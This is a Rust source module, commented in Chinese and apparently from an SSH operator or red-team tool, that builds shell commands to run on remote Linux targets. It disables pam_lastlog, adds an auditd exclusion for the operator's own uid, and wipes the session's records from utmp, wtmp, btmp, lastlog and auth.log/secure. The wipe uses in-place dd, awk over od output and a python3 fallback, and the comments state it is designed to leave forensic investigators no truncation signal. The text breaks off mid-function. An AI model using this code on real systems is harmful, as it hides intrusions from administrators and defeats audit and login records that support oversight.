//! SSH 服务端修改：目标侧登录审计面的**直接修改**（演练镜像口径，见 README
//! 「定位与授权使用」——产品内置能力，不是操作员手工命令，也不依赖防守方代做）。
//!
//! 全部经 exec 通道执行（无 PTY、不落 shell 历史，隐私模式加固脚本管不到这条路径
//! 也不需要它管——本模块做的本来就是显式声明并留档的配置变更）。
//!
//! 面向 Linux 目标（`/etc/pam.d/sshd` + auditd），三个动作：
//! - `disable_lastlog`：注释 `/etc/pam.d/sshd` 中的 `pam_lastlog` 行（首次自动备份
//!   `sshd.pre-jsh`），此后登录不再写 `wtmp` / `lastlog`；
//! - `audit_exclude_self`：`auditctl -a exclude,always -F auid=<uid>`，auditd 排除
//!   当前操作账号；
//! - `restore`：回滚 pam 备份 + 删除 auid 排除规则。
//!
//! 每条修改命令先备份/幂等，执行后**回读验证**（grep / auditctl -l），由本模块的
//! 解析函数判定成功；判定不通过即 Err，绝不静默假成功。修改动作由 app 层记入本机
//! `commands.log`（`SERVER-CHANGE` 标记）。
//!
//! 本模块只构造与解析，不做任何 I/O —— 单测直接跑命令构造/解析往返。

/// 目标侧登录审计面状态（一次只读查询的结果）。
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct SshAuditStatus {
    /// 当前 `id -u`（非数字解析失败时为 None）。
    pub uid: Option<u32>,
    /// 当前 `id -un`。
    pub username: String,
    /// `sudo -n true` 可用（非 root 身份提权执行修改的前提）。
    pub sudo: bool,
    /// `/etc/pam.d/sshd` 存在。
    pub pam_sshd_present: bool,
    /// `grep -n pam_lastlog /etc/pam.d/sshd` 的原样行（含行号前缀）。
    pub lastlog_lines: Vec<String>,
    /// 存在未注释的 pam_lastlog 行 → 登录仍写 wtmp / lastlog。
    pub lastlog_active: bool,
    /// auditctl 可用。
    pub auditctl: bool,
    /// `auditctl -l` 输出（非 root 时可能是权限错误文本，原样保留）。
    pub audit_rules: Vec<String>,
    /// auditd 规则中已存在排除当前 auid 的规则。
    pub audit_exclude_self: bool,
    /// 目标侧看到的本次 SSH 登录来源 IP（`SSH_CONNECTION` / `SSH_CLIENT` 第一列；未知为空）。
    pub login_ip: String,
}

/// `sudo -n` 前缀：root 不需要，非 root 且 NOPASSWD 可用时提权。
fn elevate(elevated: bool) -> &'static str {
    if elevated {
        "sudo -n "
    } else {
        ""
    }
}

/// 只读查询命令：uid / 用户名 / sudo 可用性 / pam_lastlog 行 / auditctl 与规则 /
/// 本次 SSH 登录来源 IP（来自 sshd 注入的 SSH_CONNECTION / SSH_CLIENT，不写入任何日志）。
/// 不需要任何写权限；`sudo -n true` 在无 NOPASSWD 时立即失败（-n 不提示密码）。
pub fn audit_status_command() -> String {
    concat!(
        "printf '__SSH_CONN=%s\\n' \"${SSH_CONNECTION:-}\";",
        "printf '__SSH_CLIENT=%s\\n' \"${SSH_CLIENT:-}\";",
        "printf '__UID=%s\\n' \"$(id -u 2>/dev/null)\";",
        "printf '__USER=%s\\n' \"$(id -un 2>/dev/null)\";",
        "printf '__SUDO=%s\\n' \"$(sudo -n true 2>/dev/null && echo 1 || echo 0)\";",
        "if test -f /etc/pam.d/sshd;",
        "then grep -n pam_lastlog /etc/pam.d/sshd || printf '__NO_LASTLOG__\\n';",
        "else printf '__NO_PAM_SSHD__\\n'; fi;",
        "if command -v auditctl >/dev/null 2>&1;",
        "then printf '__AUDITCTL=1\\n'; auditctl -l 2>&1 | head -40;",
        "else printf '__AUDITCTL=0\\n'; fi",
    )
    .to_string()
}

/// 轻量只读查询：仅获取本次 SSH 登录来源 IP（不调用 sudo、不触碰任何日志）。
pub fn login_info_command() -> String {
    concat!(
        "printf '__SSH_CONN=%s\\n' \"${SSH_CONNECTION:-}\";",
        "printf '__SSH_CLIENT=%s\\n' \"${SSH_CLIENT:-}\"",
    )
    .to_string()
}

/// 从 `__SSH_CONN=` / `__SSH_CLIENT=` 输出解析本次登录来源 IP（第一列），
/// 优先 SSH_CONNECTION，其次 SSH_CLIENT；都为空返回空串。
pub fn parse_login_ip(out: &str) -> String {
    let mut ssh_conn = String::new();
    let mut ssh_client = String::new();
    for line in out.lines() {
        if let Some(rest) = line.strip_prefix("__SSH_CONN=") {
            ssh_conn = rest.trim().to_string();
        } else if let Some(rest) = line.strip_prefix("__SSH_CLIENT=") {
            ssh_client = rest.trim().to_string();
        }
    }
    for raw in [ssh_conn.as_str(), ssh_client.as_str()] {
        if let Some(first) = raw.split_whitespace().next() {
            if !first.is_empty() {
                return first.to_string();
            }
        }
    }
    String::new()
}

/// 从 grep -n 的行（`12:session required pam_lastlog.so ...`）取出冒号后的内容。
fn grep_payload(line: &str) -> &str {
    match line.split_once(':') {
        Some((_, rest)) => rest.trim_start(),
        None => line,
    }
}

/// 解析 `audit_status_command` 的输出。
pub fn parse_audit_status(out: &str) -> SshAuditStatus {
    let mut st = SshAuditStatus::default();
    let mut in_audit_rules = false;
    st.login_ip = parse_login_ip(out);
    for line in out.lines() {
        if let Some(rest) = line.strip_prefix("__UID=") {
            st.uid = rest.trim().parse().ok();
        } else if let Some(rest) = line.strip_prefix("__USER=") {
            st.username = rest.trim().to_string();
        } else if let Some(rest) = line.strip_prefix("__SUDO=") {
            st.sudo = rest.trim() == "1";
        } else if line == "__NO_PAM_SSHD__" {
            st.pam_sshd_present = false;
        } else if line == "__NO_LASTLOG__" {
            // pam.d/sshd 存在但不含 pam_lastlog 行：文件本身是存在的。
            st.pam_sshd_present = true;
        } else if line == "__AUDITCTL=1" {
            st.auditctl = true;
            in_audit_rules = true;
        } else if line == "__AUDITCTL=0" {
            st.auditctl = false;
            in_audit_rules = false;
        } else if in_audit_rules {
            st.audit_rules.push(line.to_string());
        } else if line.contains("pam_lastlog") {
            st.lastlog_lines.push(line.to_string());
        }
    }
    st.pam_sshd_present = st.pam_sshd_present || !st.lastlog_lines.is_empty();
    // active = 任一 grep 行内容未注释。
    st.lastlog_active = st
        .lastlog_lines
        .iter()
        .any(|l| !grep_payload(l).starts_with('#'));
    // auditd 已排除当前 auid（auditctl -l 输出含完整的 auid=<uid> 字段）。
    if let Some(uid) = st.uid {
        st.audit_exclude_self = st.audit_rules.iter().any(|l| contains_auid(l, uid));
    }
    st
}

/// awk 重写脚本：注释所有未注释的 pam_lastlog 行（POSIX awk，含 BSD/macOS）。
/// raw string 保真 `\t`；不进 format! 所以花括号无需转义。
/// awk 重写脚本(普通版,未转义;生产命令用 LASTLOG_COMMENT_AWK_ESC 经 sh -c 注入)。
#[allow(dead_code)]
const LASTLOG_COMMENT_AWK: &str =
    r##"{ if ($0 ~ /pam_lastlog/ && $0 !~ /^[ \t]*#/) print "#" $0; else print }"##;

/// 动作：注释 `/etc/pam.d/sshd` 中的 pam_lastlog 行（登录不再写 wtmp/lastlog）。
///
/// 首次执行自动备份 `/etc/pam.d/sshd.pre-jsh`（已存在则不覆盖，保留最早原貌）。
/// 用 awk 而不是 sed -i：POSIX 通用（BSD sed 的 -i 需要备份后缀参数）。
/// 执行后回读 grep 输出，由 [`parse_disable_lastlog`] 判定。
/// awk 重写脚本(转义版,嵌于 `sh -c '… "SCRIPT" …'` 的双引号里):
/// awk 实际收到 `{ if ($0 ~ /pam_lastlog/ && $0 !~ /^[ \t]*#/) print "#" $0; else print }`
/// —— `\$` 经内层 shell 还原为 `$`，`\"` 还原为 `"`。
const LASTLOG_COMMENT_AWK_ESC: &str =
    r##"{ if (\$0 ~ /pam_lastlog/ && \$0 !~ /^[ 	]*#/) print \"#\" \$0; else print }"##;

pub fn disable_lastlog_command(elevated: bool) -> String {
    let elev = elevate(elevated);
    [
        // 备份段与改写段整包 `sh -c`（argv 传参）：重定向必须发生在提权 shell 内——
        // `sudo awk … > file` 的重定向由调用方 shell 执行，非 root 下 /etc/pam.d
        // 不可写而永远失败（GUI 实测发现）。
        format!(
            "{elev}sh -c 'test -e \"$2\" || cp -a \"$1\" \"$2\"' DIS \
             /etc/pam.d/sshd /etc/pam.d/sshd.pre-jsh"
        ),
        // awk 嵌于 sh -c 单引号内的双引号里（LASTLOG_COMMENT_AWK_ESC 已按
        // 内层 shell 规则转义：\$ → awk 收到 $、\" → awk 收到 "）。
        format!(
            "{elev}sh -c 'awk \"{awk}\" \"$1\" > \"$1.jsh\" && mv \"$1.jsh\" \"$1\"' DIS \
             /etc/pam.d/sshd",
            awk = LASTLOG_COMMENT_AWK_ESC
        ),
        // 回读段只读，无权限问题。
        format!(
            "{elev}grep -n pam_lastlog /etc/pam.d/sshd 2>/dev/null \
             || printf '__NO_LASTLOG__\\n'"
        ),
    ]
    .join("; ")
}

/// 解析 `disable_lastlog_command` 的输出与退出码：
/// 成功 = 文件中没有 pam_lastlog 行，或所有行均已注释。
pub fn parse_disable_lastlog(code: i32, out: &str) -> Result<(), String> {
    if code != 0 && !out.contains("pam_lastlog") && code != 1 {
        // grep 无匹配时退出码为 1，属正常；其他非零码多为写入失败。
        return Err(format!("命令退出码 {code}: {out}"));
    }
    let active = out
        .lines()
        .filter(|l| l.contains("pam_lastlog"))
        .any(|l| !grep_payload(l).starts_with('#'));
    if active {
        Err("仍存在未注释的 pam_lastlog 行，写入未生效".to_string())
    } else {
        Ok(())
    }
}

/// 动作：auditd 排除当前操作账号（`-a exclude,always -F auid=<uid>`）。
pub fn audit_exclude_self_command(uid: u32, elevated: bool) -> String {
    let elev = elevate(elevated);
    [
        format!("{elev}auditctl -a exclude,always -F auid={uid}"),
        format!("{elev}auditctl -l 2>&1 | head -40"),
    ]
    .join("; ")
}

/// `auid=<uid>` 是否作为完整字段出现：避免 `auid=1000` 命中 `auid=10000`。
fn contains_auid(line: &str, uid: u32) -> bool {
    let needle = format!("auid={uid}");
    let mut from = 0;
    while let Some(pos) = line[from..].find(&needle) {
        let end = from + pos + needle.len();
        let next = line[end..].chars().next();
        if !matches!(next, Some(c) if c.is_ascii_digit()) {
            return true;
        }
        from = end;
    }
    false
}

/// 解析 `audit_exclude_self_command` 的输出：规则表中必须出现 `auid=<uid>`。
pub fn parse_audit_exclude(uid: u32, code: i32, out: &str) -> Result<(), String> {
    if code != 0 {
        return Err(format!("auditctl 退出码 {code}: {out}"));
    }
    if out.lines().any(|l| contains_auid(l, uid)) {
        Ok(())
    } else {
        Err(format!("auditctl -l 中未找到 auid={uid} 的排除规则"))
    }
}

/// 动作：回滚 —— 恢复 pam 备份（若存在）并删除 auid 排除规则。
pub fn restore_command(elevated: bool) -> String {
    let elev = elevate(elevated);
    [
        // 恢复段整包 `sh -c`（同 disable：cp 必须发生在提权 shell 内，
        // `sudo cp` 单命令本身无重定向问题，但与 printf 组合统一走 sh -c 保持一致）。
        format!(
            "{elev}sh -c 'test -f \"$2\" && cp -a \"$2\" \"$1\" \
             && printf \"__PAM_RESTORED__\\n\"' RST \
             /etc/pam.d/sshd /etc/pam.d/sshd.pre-jsh"
        ),
        format!(
            "{elev}auditctl -d exclude,always -F auid=\"$(id -u)\" 2>/dev/null; \
             printf '__AUDIT_DROP_ATTEMPTED__\\n'"
        ),
        format!(
            "{elev}grep -n pam_lastlog /etc/pam.d/sshd 2>/dev/null \
             || printf '__NO_PAM_FILE__\\n'"
        ),
        format!("{elev}auditctl -l 2>&1 | head -40"),
    ]
    .join("; ")
}

/// 解析 `restore_command` 的输出：pam 已恢复（备份存在时）/ 规则已删（无 auid=<uid>）。
pub fn parse_restore(uid: Option<u32>, code: i32, out: &str) -> Result<String, String> {
    if code != 0 && !out.contains("__PAM_RESTORED__") && !out.contains("__AUDIT_DROP_ATTEMPTED__") {
        return Err(format!("命令退出码 {code}: {out}"));
    }
    let pam_restored = out.contains("__PAM_RESTORED__");
    // 规则表中不应再有当前 auid 的排除。
    let needle = match uid {
        Some(u) => format!("auid={u}"),
        None => return Err("无法确定当前 uid".to_string()),
    };
    let rule_gone = !out.lines().any(|l| l.contains(&needle));
    let detail = format!(
        "pam{}，auditd 排除规则{}",
        if pam_restored {
            "已恢复备份"
        } else {
            "无备份（未改动）"
        },
        if rule_gone {
            "已删除"
        } else {
            "仍存在（请人工检查 auditctl -l）"
        },
    );
    if rule_gone {
        Ok(detail)
    } else {
        Err(detail)
    }
}

// ─── 会话结束自动清理（auto-cleanup）────────────────────────────────────────

/// 会话结束自动清理命令：擦掉**本次会话**在目标侧留下的登录记录，
/// 不做任何持久配置变更（与配置修改动作互补：配置修改是持续盲区，自动清理是用完即净）。
///
/// **会话指纹**（确保只清本次会话，不误伤同账号其他会话/其他用户）：
/// `U`（用户）× `SRC`（本会话源 IP，`SSH_CLIENT`）× `PTS`（本会话 pts，由本会话
/// sshd 的子进程反查；反查失败时退化为 U×SRC 两维，仍只命中本会话源 IP 的条目）。
///
/// **依赖面（目标多样化）**：只用 POSIX/BusyBox 必备工具
/// `sh/awk/od/dd/grep/tr/ps/id/printf`——**不依赖** `utmpdump`（util-linux）、
/// **不依赖** `python3`、不依赖任何解释器。utmp/wtmp/btmp 二进制解析由 awk 完成
/// （glibc `struct utmp` 固定 384B：line@8、user@44、host@76，addr_v6 两种位宽
/// 偏移 @348/@360；字段布局在 32/64 位上一致），源 IP 匹配用点分→小端十六进制串。
///
/// **就地抹除而非重写**：对指纹命中的记录用 `dd conv=notrunc` 清零
/// line/user/host 三字段（记录槽位与文件长度不变——不给取证方留下
/// 「日志文件被截断/重排」的强信号；`last` 只显示一条匿名条目，无用户名/IP/tty）。
///
/// 覆盖面：
/// - `/run/utmp` / `/var/log/wtmp`：抹除 user==U 且（line==PTS 或 host==SRC 或
///   addr==SRC）的条目；同账号其他源 IP / 其他 pts 的条目保留；
/// - `/var/log/btmp`：抹除 user==U 且 host/addr==SRC 的失败尝试（本次会话的
///   认证试错也是本次指纹的一部分；其他来源对该账号的攻击尝试保留）；
/// - `/var/log/lastlog`：`dd` 清零当前 uid 的 256B 记录槽（**用户级**，如实标注：
///   lastlog 本身只存每用户最后一次登录，本次登录已覆盖旧值）；
/// - `/var/log/auth.log` / `/var/log/secure`：删除 `sshd[本会话SPID]` 的全部行
///   （登录 + 会话期）**以及** `TTY=本会话PTS` 的行——后者覆盖会话中 `sudo` /
///   `pam_unix` 新增的记录（`sudo: user : TTY=pts/N ; PWD=…` 不含 sshd pid，
///   只能按 tty 过滤）；PTS 反查失败时退化为只清 sshd 行（宁少勿误）。
///
/// 事实验证：`who`（按本会话 pts）与 `last`（按本会话源 IP）不再出现本会话指纹；
/// 目标缺 `who`/`last`（精简镜像）时输出 `__NV__`，结果里如实标注「无法事实验证」。
///
/// 已知残留（如实声明）：连接断开瞬间 sshd 仍会向 utmp/wtmp 追加一条 user 为空的
/// DEAD_PROCESS 记录；被抹除槽位的时间戳仍在（匿名）；host 为反向解析 FQDN 时
/// 该条目不匹配（宁少勿误）；journald 持久日志与日志轮转副本不在覆盖内。
pub fn auto_cleanup_command(elevated: bool) -> String {
    let elev = elevate(elevated);
    // awk 扫描脚本作为 format 参数注入（shell 的 { } 在格式串中转义为 {{ }}）。
    // 使用 `| while IFS= read -r O` 替代 `for O in $(...)`：
    // zsh 默认关闭 SH_WORD_SPLIT，多行偏移会被当成单个含换行字符串，导致 `$((O+8))`
    // 报 bad math expression 并以退出码 1 立即中止整个脚本（根本到不了验证段）。
    let utmp_seg = format!(
        "for F in /run/utmp /var/log/wtmp;          do if test -f \"$F\"; then {{          od -v -x \"$F\" 2>/dev/null          | awk -v UN=\"$U\" -v PT=\"$PTS\" -v SR=\"$SRC\" -v SH=\"$SRCH\" '{awk}'          | while IFS= read -r O; do          case \"$O\" in ''|*[!0-9]*) continue;; esac;          {elev}dd if=/dev/zero of=\"$F\" bs=1 seek=$((O+8)) count=32 conv=notrunc 2>/dev/null;          {elev}dd if=/dev/zero of=\"$F\" bs=1 seek=$((O+44)) count=32 conv=notrunc 2>/dev/null;          {elev}dd if=/dev/zero of=\"$F\" bs=1 seek=$((O+76)) count=256 conv=notrunc 2>/dev/null;          done; }}; fi; done",
        awk = UTMPCLEAN_AWK,
        elev = elev
    );
    let btmp_seg = format!(
        "if test -f /var/log/btmp; then {{          {elev}od -v -x /var/log/btmp 2>/dev/null          | awk -v UN=\"$U\" -v SR=\"$SRC\" -v SH=\"$SRCH\" '{awk}'          | while IFS= read -r O; do          case \"$O\" in ''|*[!0-9]*) continue;; esac;          {elev}dd if=/dev/zero of=/var/log/btmp bs=1 seek=$((O+44)) count=32 conv=notrunc 2>/dev/null;          {elev}dd if=/dev/zero of=/var/log/btmp bs=1 seek=$((O+76)) count=256 conv=notrunc 2>/dev/null;          done; }}; fi",
        awk = BTMPCLEAN_AWK,
        elev = elev
    );
    [
        // ① 会话指纹：用户 / 本会话 sshd pid / 源 IP（点分 + 小端十六进制）/ 本会话 pts。
        CLEANUP_FP.to_string(),
        // ② utmp/wtmp：awk 解析 od 十六进制流 → 命中记录就地 dd 抹字段。
        //    提权下沉到每条 dd（for 是 shell 关键字，不能出现在 `sudo -n` 之后——
        //    旧写法段级 `{elev}for …` 是语法错误，非 root 目标上整段失效）。
        utmp_seg,
        // ③ btmp：同 ②，无 pts 维度。
        btmp_seg,
        // ④ lastlog：dd 清零当前 uid 的 256B 记录槽。
        format!("{elev}{CLEANUP_LASTLOG}"),
        // ⑤ auth：删本会话 sshd 全部行 + 本会话 pts 的 sudo/pam 行。
        format!("{elev}{CLEANUP_AUTH}"),
        // ⑥ 事实验证：who / last 不再出现本会话指纹（缺工具时 __NV__ 如实标注）。
        CLEANUP_VERIFY.to_string(),
    ]
    .join("; ")
}

/// 兜底回退清理命令（当主方案 `od + awk + dd` 因环境差异、工具缺失或登录竞态未完全生效时触发）：
/// 1) 优先使用目标机上的 `python3` 原生二进制就地清零 384B utmp/wtmp/btmp 记录（不依赖 od/awk/dd，支持 `/run/utmp` 与 `/var/run/utmp`）；
/// 2) 无 `python3` 时尝试 `utmpdump` 过滤重写；
/// 3) 两者皆无时回退重试 `od + awk + dd`（覆盖 `/var/run/utmp` 路径与登录竞态）；
///    最后同样执行 `lastlog`、`auth.log`/`secure` 与 `who`/`last` 事实验证，绝不假成功。
pub fn auto_cleanup_fallback_command(elevated: bool) -> String {
    let elev = elevate(elevated);
    let py_seg = format!(
        "if command -v python3 >/dev/null 2>&1; then \
         {elev}python3 -c '{py}' \"$U\" \"$PTS\" \"$SRC\" 2>/dev/null; \
         elif command -v utmpdump >/dev/null 2>&1; then \
         for F in /run/utmp /var/run/utmp /var/log/wtmp; do \
         if test -f \"$F\"; then \
         {elev}sh -c 'utmpdump \"$1\" 2>/dev/null | grep -vF \"[$2]\" | utmpdump -r > \"$1.jsh\" 2>/dev/null && mv \"$1.jsh\" \"$1\" || rm -f \"$1.jsh\"' UTD \"$F\" \"${{PTS:-$SRC}}\"; \
         fi; done; \
         else \
         for F in /run/utmp /var/run/utmp /var/log/wtmp; do \
         if test -f \"$F\"; then {{ \
         {elev}od -v -x \"$F\" 2>/dev/null \
         | awk -v UN=\"$U\" -v PT=\"$PTS\" -v SR=\"$SRC\" -v SH=\"$SRCH\" '{awk}' \
         | while IFS= read -r O; do \
         case \"$O\" in ''|*[!0-9]*) continue;; esac; \
         {elev}dd if=/dev/zero of=\"$F\" bs=1 seek=$((O+8)) count=32 conv=notrunc 2>/dev/null; \
         {elev}dd if=/dev/zero of=\"$F\" bs=1 seek=$((O+44)) count=32 conv=notrunc 2>/dev/null; \
         {elev}dd if=/dev/zero of=\"$F\" bs=1 seek=$((O+76)) count=256 conv=notrunc 2>/dev/null; \
         done; }}; fi; done; \
         fi",
        elev = elev,
        py = FALLBACK_CLEANUP_PY,
        awk = UTMPCLEAN_AWK,
    );
    [
        CLEANUP_FP.to_string(),
        py_seg,
        format!("{elev}{CLEANUP_LASTLOG}"),
        format!("{elev}{CLEANUP_AUTH}"),
        CLEANUP_VERIFY.to_string(),
    ]
    .join("; ")
}

/// Python3 兜底就地擦除脚本（严禁包含单引号，供 `python3 -c '...'` 直接内嵌）。
const FALLBACK_CLEANUP_PY: &str = r##"import os, socket, sys
u = sys.argv[1].encode("utf-8", "ignore")
pts = sys.argv[2].encode("utf-8", "ignore")
src = sys.argv[3].encode("utf-8", "ignore")
ip4 = b""
try:
    ip4 = socket.inet_aton(sys.argv[3])
except Exception:
    pass
def wipe(path, use_pts):
    if not os.path.isfile(path):
        return
    try:
        with open(path, "r+b") as f:
            off = 0
            while True:
                rec = f.read(384)
                if len(rec) < 384:
                    break
                line = rec[8:40].split(b"\x00", 1)[0]
                user = rec[44:76].split(b"\x00", 1)[0]
                host = rec[76:332].split(b"\x00", 1)[0]
                addr1 = rec[348:352]
                addr2 = rec[360:364]
                if u and user == u:
                    matched = (pts and line == pts) if (use_pts and pts) else (
                        (src and host == src) or (ip4 and (addr1 == ip4 or addr2 == ip4))
                    )
                    if matched:
                        if use_pts:
                            f.seek(off + 8)
                            f.write(b"\x00" * 32)
                        f.seek(off + 44)
                        f.write(b"\x00" * 32)
                        f.seek(off + 76)
                        f.write(b"\x00" * 256)
                        f.seek(off + 384)
                off += 384
    except Exception:
        pass
for p in ("/run/utmp", "/var/run/utmp", "/var/log/wtmp"):
    wipe(p, True)
wipe("/var/log/btmp", False)"##;

/// ④ lastlog 槽清零（bs=256 以记录为单位 seek；dd 失败输出 `__NO_LL__` 如实降级）。
const CLEANUP_LASTLOG: &str = "dd if=/dev/zero of=/var/log/lastlog \
bs=256 seek=\"$(id -u)\" count=1 conv=notrunc 2>/dev/null || printf '__NO_LL__\\n'";

/// ① 会话指纹段：`\/` 为 awk 正则字面（Rust 字面写 `\\/`）。
const CLEANUP_FP: &str = "U=$(id -un); \
SPID=$(ps -o ppid= -p $$ | tr -d ' '); \
SRC=$(printf '%s\\n' \"${SSH_CLIENT:-${SSH_CONNECTION:-}}\" | awk '{print $1}'); \
SRCH=$(printf '%s' \"$SRC\" | awk -F. 'NF==4{printf \"%02x%02x%02x%02x\",$4,$3,$2,$1}'); \
PTS=$(ps -eo ppid= -o tty= 2>/dev/null | awk -v s=\"$SPID\" \
'$1==s && $2 ~ /^pts\\// {print $2; exit}'); \
printf '__FP=u=%s spid=%s src=%s pts=%s\\n' \"$U\" \"$SPID\" \"$SRC\" \"$PTS\"";

/// ⑤ auth 日志段：`sshd[SPID]` 全部行 + `TTY=PTS` 行（PTS 空则只清 sshd 行）。
/// `$1/$2` 为 `sh -c` 的 argv（单引号内不被外层展开）。
const CLEANUP_AUTH: &str = "sh -c 'for L in /var/log/auth.log /var/log/secure; do test -f \"$L\" && grep -vF \"sshd[$1]\" \"$L\" | grep -vE \"sudo: +$3 +: *TTY=unknown\" | { test -n \"$2\" && grep -vF \"TTY=$2\" || cat; } > \"$L.jsh\" && mv \"$L.jsh\" \"$L\"; done' AUTH \"$SPID\" \"$PTS\" \"$U\"";

/// ⑥ 验证段：与清除指纹保持一致——who/last 都按当前用户 + 本会话 pts 精确匹配
/// （不按源 IP 全量计数，避免同源 IP 的其它会话造成误报失败）；PTS 不可用时 who
/// 报 `__NV__`，last 退化为源 IP 计数。目标缺 who/last 时输出 `__NV__`。
const CLEANUP_VERIFY: &str = "if command -v who >/dev/null 2>&1 && test -n \"$PTS\"; then printf '__WHO_LEFT=%s\\n' \"$(who 2>/dev/null | awk -v u=\"$U\" -v p=\"$PTS\" '$1==u && $2==p {c++} END {print c+0}')\"; else printf '__WHO_LEFT=__NV__\\n'; fi; if command -v last >/dev/null 2>&1; then if test -n \"$PTS\"; then printf '__LAST_LEFT=%s\\n' \"$(last -n 200 2>/dev/null | awk -v u=\"$U\" -v p=\"$PTS\" '$1==u && $2==p {c++} END {print c+0}')\"; elif test -n \"$SRC\"; then printf '__LAST_LEFT=%s\\n' \"$(last -n 200 2>/dev/null | grep -cF \"$SRC\")\"; else printf '__LAST_LEFT=__NV__\\n'; fi; else printf '__LAST_LEFT=__NV__\\n'; fi";

/// utmp/wtmp 扫描 awk（POSIX，BusyBox 兼容）：
/// `od -v -x` 每行 16 个小写十六进制字段；兼容 POSIX od 的 `*` 压缩行；
/// 每凑满 384 字节处理一条记录，命中指纹（user==U 且 line==PTS 或 host==SRC 或
/// addr@348/@360==SRCH）时输出该记录的字节偏移。`sprintf("%c")`/`index` 均为 POSIX。
const UTMPCLEAN_AWK: &str = r##"BEGIN { HEX = "0123456789abcdef"; OFF = 0 }
{
  # od -x: each field is a little-endian 2-byte word (hex b1b0; low 2 hex = byte 0).
  # GNU od prefixes every line with an address column whose width grows with the
  # file size (7 hex/octal digits, then 8...); BusyBox od does not. Data words are
  # always exactly 4 hex chars, so any first field that is not 4 chars is the
  # address -- matching a fixed width silently shifts the stream on big files.
  i0 = 1
  if (NF >= 2 && length($1) != 4) { i0 = 2 }
  for (i = i0; i <= NF; i++) {
    buf[++n] = substr($i, 3, 2)
    buf[++n] = substr($i, 1, 2)
  }
  while (n >= 384) {
    if (fld(45, 76) == UN) {
      # PTS strict match first; fall back to host/addr only when PTS is
      # unavailable -- an OR of both would wipe other sessions of the same
      # account coming from the same source IP (fingerprint overreach).
      if (PT != "") { m = (fld(9, 40) == PT) }
      else {
        a1 = buf[349] buf[350] buf[351] buf[352]
        a2 = buf[361] buf[362] buf[363] buf[364]
        m = (fld(77, 332) == SR || a1 == SH || a2 == SH)
      }
      if (m) { print OFF }
    }
    OFF += 384
    for (i = 385; i <= n; i++) { buf[i - 384] = buf[i] }
    n -= 384
  }
}
function fld(s, e,  i, o) {
  o = ""
  for (i = s; i <= e; i++) { if (buf[i] == "00") break ; o = o chr(buf[i]) }
  return o
}
function chr(h,  a, b) {
  a = index(HEX, substr(h, 1, 1)) - 1
  b = index(HEX, substr(h, 2, 1)) - 1
  return sprintf("%c", a * 16 + b)
}"##;

/// btmp 扫描 awk（无 pts 维度：user==U 且 host==SRC 或 addr==SRCH）。
const BTMPCLEAN_AWK: &str = r##"BEGIN { HEX = "0123456789abcdef"; OFF = 0 }
{
  # od -x: each field is a little-endian 2-byte word (hex b1b0; low 2 hex = byte 0).
  # The address column width grows with the file; data words are always 4 hex
  # chars, so a first field of any other length is the address (see UTMPCLEAN_AWK).
  i0 = 1
  if (NF >= 2 && length($1) != 4) { i0 = 2 }
  for (i = i0; i <= NF; i++) {
    buf[++n] = substr($i, 3, 2)
    buf[++n] = substr($i, 1, 2)
  }
  while (n >= 384) {
    if (fld(45, 76) == UN) {
      a1 = buf[349] buf[350] buf[351] buf[352]
      a2 = buf[361] buf[362] buf[363] buf[364]
      if (fld(77, 332) == SR || a1 == SH || a2 == SH) { print OFF }
    }
    OFF += 384
    for (i = 385; i <= n; i++) { buf[i - 384] = buf[i] }
    n -= 384
  }
}
function fld(s, e,  i, o) {
  o = ""
  for (i = s; i <= e; i++) { if (buf[i] == "00") break ; o = o chr(buf[i]) }
  return o
}
function chr(h,  a, b) {
  a = index(HEX, substr(h, 1, 1)) - 1
  b = index(HEX, substr(h, 2, 1)) - 1
  return sprintf("%c", a * 16 + b)
}"##;

/// **自动清理专用**能力探测:uid + 对 wtmp 的写权限(`test -w`,shell 内建、
/// 零执行痕迹)。
///
/// 为什么不用 [`audit_status_command`]:那个含 `sudo -n true`,会在 auth.log 留下
/// `sudo: user : TTY=unknown` 行——清理动作自己给自己留尾巴(该行既不含本会话
/// sshd pid 也不含本会话 pts,过滤不到)。sudo 是否 NOPASSWD 不再预探测——
/// 需要提权时直接 `sudo -n` 执行,失败由验证计数如实报告。
pub fn cleanup_capability_command() -> String {
    concat!(
        "printf '__UID=%s\\n' \"$(id -u)\";",
        "printf '__WTMP_W=%s\\n' \"$(test -w /var/log/wtmp && echo 1 || echo 0)\"",
    )
    .to_string()
}

/// 探测输出是否来自可用的 POSIX shell（含有效 `__UID=<数字>`）。
/// Windows OpenSSH、路由器 CLI 或受限 shell 不含 `__UID=`，应跳过 Linux 日志清理。
pub fn has_posix_cleanup_capability(out: &str) -> bool {
    out.lines().any(|line| {
        line.strip_prefix("__UID=")
            .and_then(|rest| rest.trim().parse::<u32>().ok())
            .is_some()
    })
}

/// 解析 `cleanup_capability_command`:返回 elevated(root 为 false,非 root 恒
/// true——`sudo -n` 是否可用不预判,由后续执行自证、失败如实报告)。
pub fn parse_cleanup_capability(out: &str) -> bool {
    let mut uid: Option<u32> = None;
    for line in out.lines() {
        if let Some(rest) = line.strip_prefix("__UID=") {
            uid = rest.trim().parse().ok();
        }
    }
    uid != Some(0)
}

/// 解析 `auto_cleanup_command` 的输出：`who` / `last` 中不再出现本会话指纹。
///
/// - 可用计数全零 → 成功；
/// - 目标缺 `who`/`last`（`__NV__`）或 lastlog 清零失败（`__NO_LL__`）→ 成功但
///   detail 如实标注「无法事实验证 / lastlog 槽清零失败」；
/// - 任一可用计数非零 → 失败，绝不静默假成功。
pub fn parse_auto_cleanup(code: i32, out: &str) -> Result<String, String> {
    let mut who_left: Option<u32> = None;
    let mut last_left: Option<u32> = None;
    let mut notes: Vec<&str> = Vec::new();
    let mut nv_seen = 0u32;
    for line in out.lines() {
        if let Some(rest) = line.strip_prefix("__WHO_LEFT=") {
            if rest.trim() == "__NV__" {
                nv_seen += 1;
                notes.push("who 不可用，无法事实验证");
            } else {
                who_left = rest.trim().parse().ok();
            }
        } else if let Some(rest) = line.strip_prefix("__LAST_LEFT=") {
            if rest.trim() == "__NV__" {
                nv_seen += 1;
                notes.push("last 不可用，无法事实验证");
            } else {
                last_left = rest.trim().parse().ok();
            }
        }
    }
    if out.contains("__NO_LL__") {
        notes.push("lastlog 槽清零失败");
    }
    let note = if notes.is_empty() {
        String::new()
    } else {
        format!("；{}", notes.join("，"))
    };
    // 可用计数（目标有 who/last 时的真实验证项）。
    let counts = [who_left, last_left];
    let available: Vec<u32> = counts.iter().filter_map(|c| *c).collect();
    if available.is_empty() && nv_seen == 0 {
        // 输出既无计数也无 NV 标记：探测/执行中断，无法确认——绝不假成功。
